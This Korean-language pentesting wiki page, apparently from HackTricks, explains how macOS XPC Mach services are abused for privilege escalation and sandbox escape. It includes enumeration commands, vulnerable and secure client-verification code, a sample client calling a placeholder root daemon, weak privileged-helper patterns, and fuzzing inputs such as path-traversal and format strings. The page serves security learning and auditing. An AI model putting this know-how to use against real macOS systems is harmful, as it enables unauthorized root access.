# <span class="translation-source-anchor" id="macos-xpc-mach-services-abuse"></span>macOS XPC Mach 서비스 악용

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

**XPC** (프로세스 간 통신)는 macOS의 기본 IPC 메커니즘입니다. 시스템 데몬은 `launchd`에 등록된 이름 있는 포트인 **Mach 서비스**를 노출하며, 다른 프로세스는 `NSXPCConnection`을 통해 여기에 연결할 수 있습니다.<sup>[[1]](#references)</sup>

**LaunchDaemon** 및 **LaunchAgent** plist에 `MachServices` 키가 있으면 이름 있는 Mach 포트가 하나 이상 등록됩니다. 이 포트는 시스템 전체에서 사용할 수 있는 XPC 엔드포인트이며, 어떤 프로세스든 연결을 시도할 수 있습니다.<sup>[[2]](#references)</sup>

> [!WARNING]
> XPC Mach 서비스는 macOS에서 **로컬 권한 상승 공격 표면 중 가장 큰 단일 요소**입니다. 최근 몇 년간 발생한 로컬 루트 익스플로잇 대부분은 LaunchDaemon의 취약한 XPC 서비스를 이용했습니다. 루트 데몬에 노출된 모든 메서드는 잠재적인 권한 상승 경로입니다.

### <span class="translation-source-anchor" id="architecture"></span>아키텍처

```
Client Process (user context)
    ↓ NSXPCConnection / xpc_connection_create_mach_service()
    ↓ Mach message via launchd
Daemon Process (root context)
    ↓ Receives XPC message
    ↓ (Should verify client identity / entitlements)
    ↓ Performs privileged operation
```

## <span class="translation-source-anchor" id="enumeration"></span>열거

### <span class="translation-source-anchor" id="finding-daemons-with-mach-services"></span>Mach 서비스를 제공하는 데몬 찾기

```bash
# Find all LaunchDaemons with MachServices
find /Library/LaunchDaemons /System/Library/LaunchDaemons -name "*.plist" -exec sh -c '
  plutil -p "{}" 2>/dev/null | grep -q "MachServices" && echo "{}"
' \; 2>/dev/null

# List active Mach services
sudo launchctl dumpstate 2>/dev/null | grep -E "name = " | sort -u | head -50

# List all launchd services
launchctl list

# Check a specific daemon's Mach services
plutil -p /Library/LaunchDaemons/com.example.daemon.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged, e.isDaemon
FROM executables e
WHERE e.isDaemon = 1
ORDER BY e.privileged DESC
LIMIT 50;"
```

### <span class="translation-source-anchor" id="enumerating-xpc-interfaces"></span>XPC 인터페이스 열거

데몬을 식별한 후 XPC 인터페이스를 리버스 엔지니어링합니다.

```bash
# Find the protocol definition in the binary
strings /path/to/daemon | grep -i "protocol\|interface\|xpc\|method"

# Use class-dump to extract ObjC protocol definitions
class-dump /path/to/daemon | grep -A20 "@protocol"

# Check for XPC service bundles inside app bundles
find /Applications -path "*/XPCServices/*.xpc" 2>/dev/null
```

## <span class="translation-source-anchor" id="xpc-client-verification-vulnerabilities"></span>XPC 클라이언트 검증 취약점

XPC 서비스에서 가장 흔한 취약점 유형은 **불충분한 클라이언트 검증**입니다. 데몬은 다음 항목을 확인해야 합니다.

1. 연결 프로세스의 **코드 서명**
2. 연결 프로세스의 **인타이틀먼트**
3. **감사 토큰** (재사용될 수 있는 PID가 아닌)

### <span class="translation-source-anchor" id="vulnerable-pattern-no-verification"></span>취약한 패턴: 검증 없음

```objc
// VULNERABLE — daemon accepts any connection
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)newConnection {
    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(MyProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];
    return YES; // No verification!
}
```

### <span class="translation-source-anchor" id="vulnerable-pattern-pid-based-verification-race-condition"></span>취약한 패턴: PID 기반 검증(경쟁 조건)

```objc
// VULNERABLE — PID can be reused between check and use
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)newConnection {
    pid_t pid = newConnection.processIdentifier;
    // Attacker can win race: spawn legitimate process → get PID → kill it → exploit process reuses PID
    if ([self isAuthorizedPID:pid]) {
        [newConnection resume];
        return YES;
    }
    return NO;
}
```

### <span class="translation-source-anchor" id="secure-pattern-audit-token-verification"></span>안전한 패턴: 감사 토큰 검증

```objc
// SECURE — Uses audit token which cannot be spoofed
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)newConnection {
    audit_token_t token = newConnection.auditToken;
    
    // Verify code signature via audit token
    SecCodeRef code = NULL;
    NSDictionary *attributes = @{(__bridge NSString *)kSecGuestAttributeAudit: 
        [NSData dataWithBytes:&token length:sizeof(token)]};
    SecCodeCopyGuestWithAttributes(NULL, (__bridge CFDictionaryRef)attributes, 
                                   kSecCSDefaultFlags, &code);
    
    // Verify the signature matches expected signing identity
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(
        CFSTR("identifier \"com.apple.expected\" and anchor apple"), 
        kSecCSDefaultFlags, &requirement);
    
    OSStatus status = SecCodeCheckValidity(code, kSecCSDefaultFlags, requirement);
    if (status == errSecSuccess) {
        [newConnection resume];
        return YES;
    }
    return NO;
}
```

## <span class="translation-source-anchor" id="attack-connecting-to-unprotected-xpc-services"></span>공격: 보호되지 않은 XPC 서비스에 연결

```objc
// Minimal XPC client — connect to a LaunchDaemon's Mach service
#import <Foundation/Foundation.h>

@protocol VulnDaemonProtocol
- (void)runCommandAsRoot:(NSString *)command withReply:(void (^)(NSString *))reply;
@end

int main(void) {
    @autoreleasepool {
        NSXPCConnection *conn = [[NSXPCConnection alloc]
            initWithMachServiceName:@"com.example.vulndaemon"
            options:NSXPCConnectionPrivileged];
        
        conn.remoteObjectInterface = [NSXPCInterface 
            interfaceWithProtocol:@protocol(VulnDaemonProtocol)];
        
        [conn resume];
        
        id<VulnDaemonProtocol> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *error) {
            NSLog(@"Connection error: %@", error);
        }];
        
        // If the daemon doesn't verify our identity, this works:
        [proxy runCommandAsRoot:@"id" withReply:^(NSString *result) {
            NSLog(@"Result: %@", result);
            // Output: uid=0(root)
        }];
        
        [[NSRunLoop currentRunLoop] run];
    }
}
```

## <span class="translation-source-anchor" id="attack-xpc-object-deserialization"></span>공격: XPC 객체 역직렬화

복잡한 객체(`NSSecureCoding`을 준수하는 객체)를 받는 XPC 서비스는 **역직렬화 공격**에 취약할 수 있습니다.

```objc
// If the daemon accepts NSObject subclasses via XPC:
// An attacker can send a crafted object that triggers:
// 1. Type confusion (wrong class instantiated)
// 2. Path traversal (filename objects with ../)
// 3. Format string bugs (string objects as format arguments)
// 4. Integer overflow (large numeric values)
```

## <span class="translation-source-anchor" id="mach-lookup-sandbox-exceptions"></span>Mach 조회 샌드박스 예외

### <span class="translation-source-anchor" id="how-exceptions-enable-sandbox-escape"></span>예외가 샌드박스 탈출을 가능하게 하는 방식

샌드박스 처리된 애플리케이션은 일반적으로 자체 XPC 서비스와만 통신할 수 있습니다. 하지만 **mach-lookup 예외**를 사용하면 시스템 전체에서 제공되는 서비스에 연결할 수 있습니다.

```xml
<!-- Entitlement granting mach-lookup exception -->
<key>com.apple.security.temporary-exception.mach-lookup.global-name</key>
<array>
    <string>com.apple.system.opendirectoryd.api</string>
    <string>com.apple.SecurityServer</string>
    <string>com.apple.CoreServices.coreservicesd</string>
</array>
```

### <span class="translation-source-anchor" id="finding-applications-with-broad-exceptions"></span>광범위한 예외가 있는 애플리케이션 찾기

```bash
# Find sandboxed apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      echo "=== $(basename "$1") ==="
      echo "$ents" | grep -B1 -A10 "mach-lookup"
    }
  }
' _ {} \; 2>/dev/null
```

### <span class="translation-source-anchor" id="sandbox-escape-chain"></span>샌드박스 탈출 체인

```
1. Compromise sandboxed app (e.g., via renderer exploit in browser/email)
2. Enumerate mach-lookup exceptions from entitlements
3. Connect to each reachable system daemon
4. Fuzz the daemon's XPC interface for vulnerabilities
5. Exploit a daemon bug → code execution outside the sandbox
6. Escalate from daemon's privilege level (often root)
```

## <span class="translation-source-anchor" id="privileged-helper-tools-smjobbless"></span>권한이 있는 헬퍼 도구(SMJobBless)

### <span class="translation-source-anchor" id="how-they-work"></span>작동 방식

`SMJobBless`는 launchd를 통해 root 권한으로 실행되는 권한 있는 헬퍼를 설치합니다. 헬퍼는 XPC를 통해 상위 앱과 통신합니다:

```
App (user context) ←→ XPC ←→ Helper (root via launchd)
```

### <span class="translation-source-anchor" id="common-vulnerability-weak-authorization"></span>일반적인 취약점: 취약한 권한 부여

```objc
// Many helpers check authorization but:
// 1. Don't verify WHO is connecting (any process can connect)
// 2. Use rights that any admin can obtain
// 3. Cache authorization decisions

// VULNERABLE helper pattern:
- (void)performPrivilegedAction:(NSString *)action
                  authorization:(NSData *)authData
                      withReply:(void (^)(BOOL))reply {
    AuthorizationRef auth;
    AuthorizationCreateFromExternalForm(
        (AuthorizationExternalForm *)authData.bytes, &auth);
    
    // Only checks if caller has generic admin right
    // But doesn't verify the caller is the app that installed the helper!
    AuthorizationItem item = {kAuthorizationRightExecute, 0, NULL, 0};
    AuthorizationRights rights = {1, &item};
    
    if (AuthorizationCopyRights(auth, &rights, NULL, 
            kAuthorizationFlagDefaults, NULL) == errAuthorizationSuccess) {
        // Performs action as root...
        reply(YES);
    }
}
```

### <span class="translation-source-anchor" id="exploiting-weak-helpers"></span>취약한 헬퍼 악용

```bash
# 1. Find installed privileged helpers
ls /Library/PrivilegedHelperTools/

# 2. Find their LaunchDaemon plists
ls /Library/LaunchDaemons/ | grep -v "com.apple"

# 3. Check the helper's XPC interface
class-dump /Library/PrivilegedHelperTools/com.example.helper | grep -A20 "@protocol"

# 4. Check if the parent app properly verifies connections
strings /Library/PrivilegedHelperTools/com.example.helper | grep -i "codesign\|requirement\|anchor\|audit"
# If no code-signing verification strings → likely vulnerable
```

## <span class="translation-source-anchor" id="xpc-fuzzing"></span>XPC 퍼징

```bash
# Basic XPC fuzzing approach:

# 1. Identify the target service and protocol
plutil -p /Library/LaunchDaemons/com.example.daemon.plist
class-dump /path/to/daemon

# 2. For each exposed method, test:
#    - NULL arguments
#    - Empty strings
#    - Very long strings (buffer overflow)
#    - Path traversal strings (../../etc/passwd)
#    - Format strings (%n%n%n%n)
#    - Integer boundary values (INT_MAX, -1, 0)
#    - Unexpected object types (send NSDictionary where NSString expected)

# 3. Monitor for crashes
log stream --predicate 'process == "daemon-name" AND (eventMessage CONTAINS "crash" OR eventMessage CONTAINS "fault")'
```

## <span class="translation-source-anchor" id="real-world-cves"></span>실제 CVE 사례

| CVE | 설명 |
|---|---|
| CVE-2023-41993 | XPC 서비스 역직렬화 취약점 |
| CVE-2022-22616 | XPC 서비스 악용을 통한 Gatekeeper 우회 |
| CVE-2021-30657 | Sysmond XPC 권한 상승 |
| CVE-2020-9839 | 시스템 데몬의 XPC 경쟁 상태 |
| CVE-2019-8802 | 클라이언트 검증이 누락된 권한 있는 헬퍼 도구<sup>[[5]](#references)</sup> |
| CVE-2023-32369 | Migraine — `systemmigrationd` XPC를 통한 SIP 우회<sup>[[3]](#references)</sup> |
| CVE-2022-26712 | PackageKit XPC 루트 권한 상승<sup>[[4]](#references)</sup> |

## <span class="translation-source-anchor" id="enumeration-script"></span>열거 스크립트

```bash
#!/bin/bash
echo "=== XPC Mach Services Security Audit ==="

echo -e "\n[*] Third-party privileged helpers:"
for helper in /Library/PrivilegedHelperTools/*; do
  [ -f "$helper" ] || continue
  echo "  $helper"
  codesign -dvv "$helper" 2>&1 | grep "Authority\|TeamIdentifier" | sed 's/^/    /'
done

echo -e "\n[*] Third-party LaunchDaemons with MachServices:"
for plist in /Library/LaunchDaemons/*.plist; do
  plutil -p "$plist" 2>/dev/null | grep -q "MachServices" && {
    echo "  $plist"
    plutil -p "$plist" | grep -A5 "MachServices" | sed 's/^/    /'
  }
done

echo -e "\n[*] User LaunchAgents with MachServices:"
for plist in ~/Library/LaunchAgents/*.plist; do
  plutil -p "$plist" 2>/dev/null | grep -q "MachServices" && {
    echo "  $plist"
    plutil -p "$plist" | grep -A5 "MachServices" | sed 's/^/    /'
  }
done
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Apple 개발자 — XPC 서비스](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingXPCServices.html)
- [2] [Apple 개발자 — 데몬 및 서비스 프로그래밍 가이드](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/Introduction.html)
- [3] [새로운 macOS 취약점 Migraine, 시스템 무결성 보호 우회 가능 — Microsoft 보안 블로그](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [4] [CVE-2022-26712: SIP 우회 개념 증명은 트윗으로도 공유 가능](https://jhftss.github.io/CVE-2022-26712-The-POC-For-SIP-Bypass-Is-Even-Tweetable/)
- [5] [Objective-See — XPC 클라이언트 검증과 Rootpipe](https://objective-see.org/blog/blog_0x3E.html)

{{#include ../../../banners/hacktricks-training.md}}
